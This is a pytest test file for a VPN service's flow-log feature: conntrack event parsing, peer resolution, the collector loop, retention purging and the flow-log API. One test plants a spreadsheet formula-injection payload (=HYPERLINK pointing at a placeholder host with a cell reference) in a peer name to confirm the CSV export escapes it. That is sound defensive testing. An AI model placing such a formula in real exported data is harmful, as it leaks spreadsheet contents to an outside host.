"""Flow logs: connections opened by VPN devices, recorded from conntrack events on the hub."""
import json
from datetime import datetime, timedelta

import pytest

from app.models.flow_log import FlowLog
from app.models.organization import Organization
from app.models.peer import Peer
from app.models.server_config import ServerConfig
from app.services import flow_log_service as fl
from app.services.flow_log_service import FlowRecorder, Resolver, parse_event, purge
from tests.test_overlays import _as, _user

NEW_TCP = ("[1734270000.5]\t    [NEW] tcp      6 120 SYN_SENT src=10.8.0.2 dst=10.10.10.5 sport=5555 dport=22 "
           "[UNREPLIED] src=10.10.10.5 dst=10.8.0.2 sport=22 dport=5555 id=3141592")
DESTROY_TCP = ("[1734270010.5]\t [DESTROY] tcp      6 src=10.8.0.2 dst=10.10.10.5 sport=5555 dport=22 packets=12 "
               "bytes=1500 src=10.10.10.5 dst=10.8.0.2 sport=22 dport=5555 packets=10 bytes=4000 [ASSURED] id=3141592")
DESTROY_ICMP = ("[DESTROY] icmp     1 src=10.8.0.2 dst=8.8.8.8 type=8 code=0 id=7 packets=1 bytes=84 "
                "src=8.8.8.8 dst=10.8.0.2 type=0 code=0 id=7 packets=1 bytes=84 id=99")


def _line(kind, ct_id, src="10.8.0.2", dst="10.10.10.5", dport=22, proto="udp"):
    counters = " packets=1 bytes=100" if kind == "DESTROY" else ""
    back = " packets=2 bytes=200" if kind == "DESTROY" else ""
    return (f"[1734270000.0] [{kind}] {proto} 17 src={src} dst={dst} sport=4000 dport={dport}{counters} "
            f"src={dst} dst={src} sport={dport} dport=4000{back} id={ct_id}")


# ── parse_event ──────────────────────────────────────────────────────────────

def test_parse_new_tcp():
    ev = parse_event(NEW_TCP)
    assert ev.kind == "NEW" and ev.ct_id == 3141592 and ev.protocol == "tcp"
    assert (ev.src, ev.dst, ev.sport, ev.dport) == ("10.8.0.2", "10.10.10.5", 5555, 22)
    assert ev.bytes_out is None and ev.bytes_in is None
    assert ev.at == datetime(2024, 12, 15, 13, 40, 0, 500000)


def test_parse_destroy_counters():
    ev = parse_event(DESTROY_TCP)
    assert ev.kind == "DESTROY"
    assert (ev.packets_out, ev.bytes_out, ev.packets_in, ev.bytes_in) == (12, 1500, 10, 4000)


def test_parse_icmp_uses_last_id():
    ev = parse_event(DESTROY_ICMP)
    assert ev.ct_id == 99 and ev.protocol == "icmp"
    assert ev.sport is None and ev.dport is None
    assert ev.at is None


@pytest.mark.parametrize("line", ["", "conntrack v1.4.7 (conntrack-tools): 3 flow events have been shown.",
                                  "[NEW] tcp src=x", "[NEW] tcp 6 src=10.0.0.1 dst=10.0.0.2 sport=1 dport=2"])
def test_parse_garbage_returns_none(line):
    assert parse_event(line) is None


# ── Resolver ─────────────────────────────────────────────────────────────────

@pytest.fixture
def net(db):
    db.add(ServerConfig(private_key="s", public_key="spub", listen_port=51820, address="10.8.0.1/24", endpoint="vpn"))
    db.add(Organization(id=2, name="Otra", slug="otra"))
    db.commit()
    owner = _user(db, "juan")
    laptop = Peer(name="laptop", peer_type="roadwarrior", private_key="k", public_key="k1",
                  assigned_ip="10.8.0.2/32", org_id=1, user_id=owner.id)
    site = Peer(name="sitio", peer_type="branch_office", private_key="k", public_key="k2",
                assigned_ip="10.8.0.3/32", org_id=2, remote_subnets=json.dumps(["10.10.0.0/16"]))
    inside = Peer(name="dentro", peer_type="roadwarrior", private_key="k", public_key="k3",
                  assigned_ip="10.10.5.5/32", org_id=2)
    db.add_all([laptop, site, inside])
    db.commit()
    return dict(laptop=laptop, site=site, inside=inside, owner=owner)


def test_resolver_most_specific(db, net):
    r = Resolver(db)
    assert r.resolve("10.10.5.5").peer_id == net["inside"].id
    assert r.resolve("10.10.9.9").peer_id == net["site"].id
    ref = r.resolve("10.8.0.2")
    assert (ref.peer_id, ref.peer_name, ref.org_id, ref.user_id) == (net["laptop"].id, "laptop", 1, net["owner"].id)
    assert r.resolve("1.2.3.4") is None
    assert r.resolve("not-an-ip") is None
    assert "10.8.0.1" in r.hub_ips


# ── FlowRecorder ─────────────────────────────────────────────────────────────

def _record(db, *lines, **kw):
    rec = FlowRecorder(**kw)
    for line in lines:
        rec.add(parse_event(line))
    rec.flush(db, Resolver(db))
    return rec


def test_recorder_new_then_destroy_one_row(db, net):
    _record(db, NEW_TCP, DESTROY_TCP)
    rows = db.query(FlowLog).all()
    assert len(rows) == 1
    row = rows[0]
    assert row.started_at == datetime(2024, 12, 15, 13, 40, 0, 500000)
    assert row.ended_at == datetime(2024, 12, 15, 13, 40, 10, 500000)
    assert (row.bytes_out, row.bytes_in, row.packets_out, row.packets_in) == (1500, 4000, 12, 10)
    assert (row.peer_id, row.peer_name, row.org_id, row.user_id) == (net["laptop"].id, "laptop", 1, net["owner"].id)
    assert (row.protocol, row.src_ip, row.dst_ip, row.src_port, row.dst_port) == ("tcp", "10.8.0.2", "10.10.10.5", 5555, 22)


def test_recorder_new_and_destroy_in_separate_flushes(db, net):
    rec = FlowRecorder()
    rec.add(parse_event(NEW_TCP))
    rec.flush(db, Resolver(db))
    rec.add(parse_event(DESTROY_TCP))
    rec.flush(db, Resolver(db))
    rows = db.query(FlowLog).all()
    assert len(rows) == 1 and rows[0].bytes_in == 4000 and rows[0].ended_at is not None


def test_recorder_destroy_without_new(db, net):
    _record(db, DESTROY_TCP)
    row = db.query(FlowLog).one()
    assert row.started_at is None and row.ended_at is not None and row.bytes_out == 1500


def test_recorder_ignores_non_peer_source_and_hub_dns(db, net):
    _record(db,
            _line("NEW", 1, src="192.168.1.9"),
            _line("NEW", 2, dst="10.8.0.1", dport=53),
            _line("NEW", 3, dst="10.8.0.1", dport=443, proto="tcp"))
    rows = db.query(FlowLog).all()
    assert [(r.dst_ip, r.dst_port) for r in rows] == [("10.8.0.1", 443)]


def test_recorder_open_cap(db, net):
    _record(db, _line("NEW", 1), _line("NEW", 2), _line("NEW", 3), _line("DESTROY", 1), max_open=2)
    rows = db.query(FlowLog).order_by(FlowLog.id).all()
    assert len(rows) == 4
    assert rows[0].ended_at is None  # forgotten: stays open
    assert rows[3].started_at is None and rows[3].bytes_out == 100


def test_recorder_handles_none_and_bad_events(db, net):
    rec = FlowRecorder()
    rec.add(None)
    assert rec.flush(db, Resolver(db)) == 0


def test_purge(db, net):
    now = datetime(2026, 12, 15, 12, 0, 0)
    old = now - timedelta(days=10)
    db.add_all([
        FlowLog(org_id=1, protocol="tcp", src_ip="10.8.0.2", dst_ip="1.1.1.1", started_at=old, ended_at=old),
        FlowLog(org_id=1, protocol="tcp", src_ip="10.8.0.2", dst_ip="1.1.1.1", started_at=now - timedelta(days=1),
                ended_at=now - timedelta(days=1)),
        FlowLog(org_id=1, protocol="tcp", src_ip="10.8.0.2", dst_ip="1.1.1.1", started_at=old),
        FlowLog(org_id=1, protocol="tcp", src_ip="10.8.0.2", dst_ip="1.1.1.1", ended_at=old),
    ])
    db.commit()
    assert purge(db, 7, now=now) == 3
    assert db.query(FlowLog).count() == 1


def test_org_delete_removes_flow_logs(client, db):
    db.add(Organization(id=2, name="Otra", slug="otra"))
    db.flush()  # PostgreSQL checks the FK and nothing orders the organization first
    db.add(FlowLog(org_id=2, protocol="tcp", src_ip="10.8.0.2", dst_ip="1.1.1.1"))
    db.add(FlowLog(org_id=1, protocol="tcp", src_ip="10.8.0.2", dst_ip="1.1.1.1"))
    db.commit()
    root = _user(db, "root")
    root.is_superadmin = True
    db.commit()
    _as(client, root)
    assert client.delete("/api/organizations/2").status_code in (200, 204)
    assert [r.org_id for r in db.query(FlowLog).all()] == [1]


# ── Collector loop ───────────────────────────────────────────────────────────

import asyncio  # noqa: E402

from tests.conftest import TestingSessionLocal  # noqa: E402


def _enable(db, on=True):
    cfg = db.query(ServerConfig).first()
    cfg.flow_logs_enabled = on
    db.commit()


async def _leader():
    return True


def _collect(monkeypatch, cmd, **kw):
    monkeypatch.setattr(fl, "conntrack_cmd", lambda: cmd)
    fl.STATUS.update(running=False, last_error=None)
    opts = dict(flush_every=0.05, check_every=0.05, retry_after=0, max_cycles=1)
    opts.update(kw)
    asyncio.run(fl.run_collector(TestingSessionLocal, _leader, **opts))


def test_collector_records_from_process(db, net, monkeypatch, tmp_path):
    _enable(db)
    script = tmp_path / "events.txt"
    script.write_text(NEW_TCP + "\n" + DESTROY_TCP + "\n")
    _collect(monkeypatch, ["sh", "-c", f"cat {script}; sleep 0.5"])
    db.expire_all()
    row = db.query(FlowLog).one()
    assert row.bytes_in == 4000 and row.ended_at is not None


def test_collector_process_dies_sets_error(db, net, monkeypatch):
    _enable(db)
    _collect(monkeypatch, ["sh", "-c", "echo boom >&2; exit 3"])
    assert fl.STATUS["running"] is False
    assert "boom" in fl.STATUS["last_error"] and "3" in fl.STATUS["last_error"]


def test_collector_missing_binary_sets_error(db, net, monkeypatch):
    _enable(db)
    _collect(monkeypatch, ["/nonexistent/conntrack"])
    assert fl.STATUS["running"] is False and fl.STATUS["last_error"]


def test_collector_idle_when_disabled(db, net, monkeypatch, tmp_path):
    witness = tmp_path / "ran"
    _collect(monkeypatch, ["sh", "-c", f"touch {witness}"])
    assert not witness.exists() and fl.STATUS["running"] is False


def test_collector_idle_when_not_leader(db, net, monkeypatch, tmp_path):
    _enable(db)
    witness = tmp_path / "ran"
    monkeypatch.setattr(fl, "conntrack_cmd", lambda: ["sh", "-c", f"touch {witness}"])

    async def follower():
        return False
    asyncio.run(fl.run_collector(TestingSessionLocal, follower, check_every=0.01, retry_after=0, max_cycles=1))
    assert not witness.exists()


def test_collector_stops_when_disabled_midway(db, net, monkeypatch):
    _enable(db)
    calls = {"n": 0}
    real = fl._read_settings

    def flip(session_factory):
        calls["n"] += 1
        enabled, days = real(session_factory)
        return (calls["n"] == 1 and enabled), days
    monkeypatch.setattr(fl, "_read_settings", flip)
    # Without the stop, `sleep 30` would keep the test waiting.
    import time
    t0 = time.monotonic()
    _collect(monkeypatch, ["sh", "-c", "exec sleep 30"])
    assert time.monotonic() - t0 < 10
    assert fl.STATUS["running"] is False and fl.STATUS["last_error"] is None


# ── API ──────────────────────────────────────────────────────────────────────

def _flow(db, org_id, dst="10.10.10.5", port=22, proto="tcp", started=None, peer_name="laptop"):
    row = FlowLog(org_id=org_id, peer_name=peer_name, protocol=proto, src_ip="10.8.0.2", src_port=4000,
                  dst_ip=dst, dst_port=port, started_at=started, bytes_out=10, bytes_in=20)
    db.add(row)
    db.commit()
    return row


def _org_admin(db, name, org_id):
    from app.models.user import User
    from app.services.auth_service import hash_password
    user = User(username=name, password_hash=hash_password("secret123"), is_admin=True, must_change_password=False,
                role="admin", org_id=org_id, is_superadmin=False)
    db.add(user)
    db.commit()
    return user


def _superadmin(db):
    user = _user(db, "root")
    user.is_superadmin = True
    db.commit()
    return user


def test_list_scoped_by_org(client, db, net):
    a = _flow(db, 1, started=datetime(2026, 12, 1))
    b = _flow(db, 2, started=datetime(2026, 12, 2))
    _as(client, _org_admin(db, "otra-admin", 2))
    assert [r["id"] for r in client.get("/api/flow-logs").json()] == [b.id]
    _as(client, _superadmin(db))
    assert [r["id"] for r in client.get("/api/flow-logs", headers={"X-Netloom-Org": "1"}).json()] == [a.id]
    assert {r["id"] for r in client.get("/api/flow-logs").json()} == {a.id, b.id}


def test_list_filters_and_order(client, db, net):
    _as(client, _superadmin(db))
    old = _flow(db, 1, started=datetime(2026, 12, 1))
    new = _flow(db, 1, started=datetime(2026, 12, 10))
    nostart = _flow(db, 1)
    nostart.ended_at = nostart.sort_at = datetime(2026, 11, 30)
    db.commit()
    udp = _flow(db, 1, dst="192.168.5.5", port=53, proto="udp", started=datetime(2026, 12, 5))
    assert [r["id"] for r in client.get("/api/flow-logs").json()] == [new.id, udp.id, old.id, nostart.id]
    ids = lambda **p: [r["id"] for r in client.get("/api/flow-logs", params=p).json()]  # noqa: E731
    assert ids(dst="192.168") == [udp.id]
    assert ids(dst_port=53) == [udp.id]
    assert ids(protocol="udp") == [udp.id]
    assert ids(since="2026-12-04T00:00:00") == [new.id, udp.id]
    assert ids(until="2026-12-04T00:00:00") == [old.id, nostart.id]
    assert ids(limit=1, offset=1) == [udp.id]
    row = client.get("/api/flow-logs", params={"dst_port": 53}).json()[0]
    assert row["dst_ip"] == "192.168.5.5" and row["bytes_in"] == 20 and row["peer_name"] == "laptop"


def test_export_csv(client, db, net):
    _flow(db, 1, started=datetime(2026, 12, 1))
    _flow(db, 2, dst="172.16.0.9", started=datetime(2026, 12, 2))
    _as(client, _org_admin(db, "otra-admin", 2))
    res = client.get("/api/flow-logs/export.csv")
    assert res.status_code == 200 and res.headers["content-type"].startswith("text/csv")
    lines = res.text.strip().splitlines()
    assert lines[0].startswith("started_at,") and len(lines) == 2 and "172.16.0.9" in lines[1]


def test_settings_superadmin_only(client, db, net):
    _as(client, _org_admin(db, "otra-admin", 2))
    assert client.get("/api/system/flow-logs").status_code == 403
    assert client.put("/api/system/flow-logs", json={"enabled": True, "retention_days": 30}).status_code == 403


def test_settings_get_put(client, db, net):
    from app.models.audit import AuditLog
    _as(client, _superadmin(db))
    fl.STATUS.update(running=False, last_error="conntrack terminó (código 1)")
    got = client.get("/api/system/flow-logs").json()
    assert got == {"enabled": False, "retention_days": 7, "running": False, "last_error": "conntrack terminó (código 1)"}
    assert client.put("/api/system/flow-logs", json={"enabled": True, "retention_days": 30}).status_code == 200
    got = client.get("/api/system/flow-logs").json()
    assert got["enabled"] is True and got["retention_days"] == 30
    for bad in (0, 91):
        assert client.put("/api/system/flow-logs", json={"enabled": True, "retention_days": bad}).status_code == 422
    assert db.query(AuditLog).filter(AuditLog.action == "flow_logs.settings").count() == 1


def test_parse_real_kernel_destroy_with_userspace_suffix():
    """Captured from conntrack v1.4.8 with nf_conntrack_acct=1 (a deletion adds [USERSPACE] portid=)."""
    line = ("[1797329874.092809]\t[DESTROY] tcp      6 8 CLOSE src=172.17.0.8 dst=1.1.1.1 sport=44268 dport=80 "
            "packets=6 bytes=326 src=1.1.1.1 dst=172.17.0.8 sport=80 dport=44268 packets=4 bytes=574 [ASSURED] "
            "id=1298888132 [USERSPACE] portid=4281529398")
    ev = parse_event(line)
    assert (ev.kind, ev.ct_id, ev.dport) == ("DESTROY", 1298888132, 80)
    assert (ev.packets_out, ev.bytes_out, ev.packets_in, ev.bytes_in) == (6, 326, 4, 574)


# ── Final review fixes ───────────────────────────────────────────────────────

def test_review_c1_one_collector_per_process(db, net, monkeypatch, tmp_path):
    """Two uvicorn servers run the lifespan twice: only one conntrack may run."""
    _enable(db)
    witness = tmp_path / "starts"
    monkeypatch.setattr(fl, "conntrack_cmd", lambda: ["sh", "-c", f"echo x >> {witness}; exec sleep 0.5"])
    fl.STATUS.update(running=False, last_error=None)

    import threading
    opts = dict(flush_every=0.05, check_every=0.05, retry_after=0, max_cycles=1)
    # serve.py runs each uvicorn server (HTTP and HTTPS) in its own thread with its own loop.
    threads = [threading.Thread(target=lambda: asyncio.run(fl.run_collector(TestingSessionLocal, _leader, **opts)))
               for _ in range(2)]
    for t in threads:
        t.start()
    for t in threads:
        t.join(10)
    assert witness.read_text().count("x") == 1


def test_review_c2_purges_while_running_and_while_disabled(db, net, monkeypatch):
    calls = []
    monkeypatch.setattr(fl, "_purge", lambda factory, days: calls.append(days))
    monkeypatch.setattr(fl, "PURGE_EVERY", 0.0)
    _enable(db)
    _collect(monkeypatch, ["sh", "-c", "exec sleep 0.6"])
    assert len(calls) > 1  # not only once at start
    calls.clear()
    _enable(db, on=False)
    _collect(monkeypatch, ["sh", "-c", "exec sleep 0.6"])
    assert calls  # retention still applies when the feature is off


def test_review_i1_failed_batch_is_retried_and_pairs(db, net, monkeypatch):
    rec = FlowRecorder()
    rec.add(parse_event(NEW_TCP))
    real_commit = db.commit
    state = {"fail": True}

    def flaky():
        if state.pop("fail", False):
            raise RuntimeError("database is locked")
        real_commit()
    monkeypatch.setattr(db, "commit", flaky)
    with pytest.raises(RuntimeError):
        rec.flush(db, Resolver(db))
    db.rollback()  # what the writer does after a failed batch
    rec.add(parse_event(DESTROY_TCP))
    rec.flush(db, Resolver(db))
    rows = db.query(FlowLog).all()
    assert len(rows) == 1 and rows[0].started_at is not None and rows[0].bytes_in == 4000


def test_review_i2_noisy_stderr_does_not_wedge(db, net, monkeypatch, tmp_path):
    _enable(db)
    events = tmp_path / "events.txt"
    events.write_text(NEW_TCP + "\n" + DESTROY_TCP + "\n")
    noise = "WARNING: We have hit ENOBUFS! We are losing events.\\n"
    cmd = ["sh", "-c", f"i=0; while [ $i -lt 4000 ]; do printf '{noise}' >&2; i=$((i+1)); done; cat {events}; exec sleep 0.3"]

    async def run():
        monkeypatch.setattr(fl, "conntrack_cmd", lambda: cmd)
        await asyncio.wait_for(fl.run_collector(TestingSessionLocal, _leader, flush_every=0.05, check_every=0.05,
                                                retry_after=0, max_cycles=1), timeout=10)
    asyncio.run(run())
    db.expire_all()
    assert db.query(FlowLog).count() == 1
    assert "ENOBUFS" in (fl.STATUS["last_error"] or "")


def test_review_i2_conntrack_gets_a_big_buffer():
    cmd = fl.conntrack_cmd()
    assert "-b" in cmd and int(cmd[cmd.index("-b") + 1]) >= 4 * 1024 * 1024


def test_review_i3_destroy_after_restart_closes_the_open_row(db, net):
    _record(db, NEW_TCP)          # collector before the restart
    _record(db, DESTROY_TCP)      # a fresh recorder after it
    rows = db.query(FlowLog).all()
    assert len(rows) == 1 and rows[0].ended_at is not None and rows[0].started_at is not None


def test_review_i3_reused_ct_id_with_another_tuple_is_not_merged(db, net):
    _record(db, NEW_TCP)
    _record(db, DESTROY_TCP.replace("dport=22", "dport=80").replace("sport=22", "sport=80"))
    assert db.query(FlowLog).count() == 2


def test_review_i4_csv_formula_injection(client, db, net):
    _flow(db, 1, started=datetime(2026, 12, 1), peer_name='=HYPERLINK("http://x/?"&A1,"x")')
    _as(client, _superadmin(db))
    body = client.get("/api/flow-logs/export.csv").text
    assert "'=HYPERLINK" in body


def test_review_i6_date_filters_keep_startless_rows(client, db, net):
    _as(client, _superadmin(db))
    row = FlowLog(org_id=1, protocol="tcp", src_ip="10.8.0.2", dst_ip="1.1.1.1", ended_at=datetime(2026, 12, 5))
    db.add(row)
    db.commit()
    ids = [r["id"] for r in client.get("/api/flow-logs", params={"since": "2026-12-04T00:00:00",
                                                                  "until": "2026-12-06T00:00:00"}).json()]
    assert ids == [row.id]
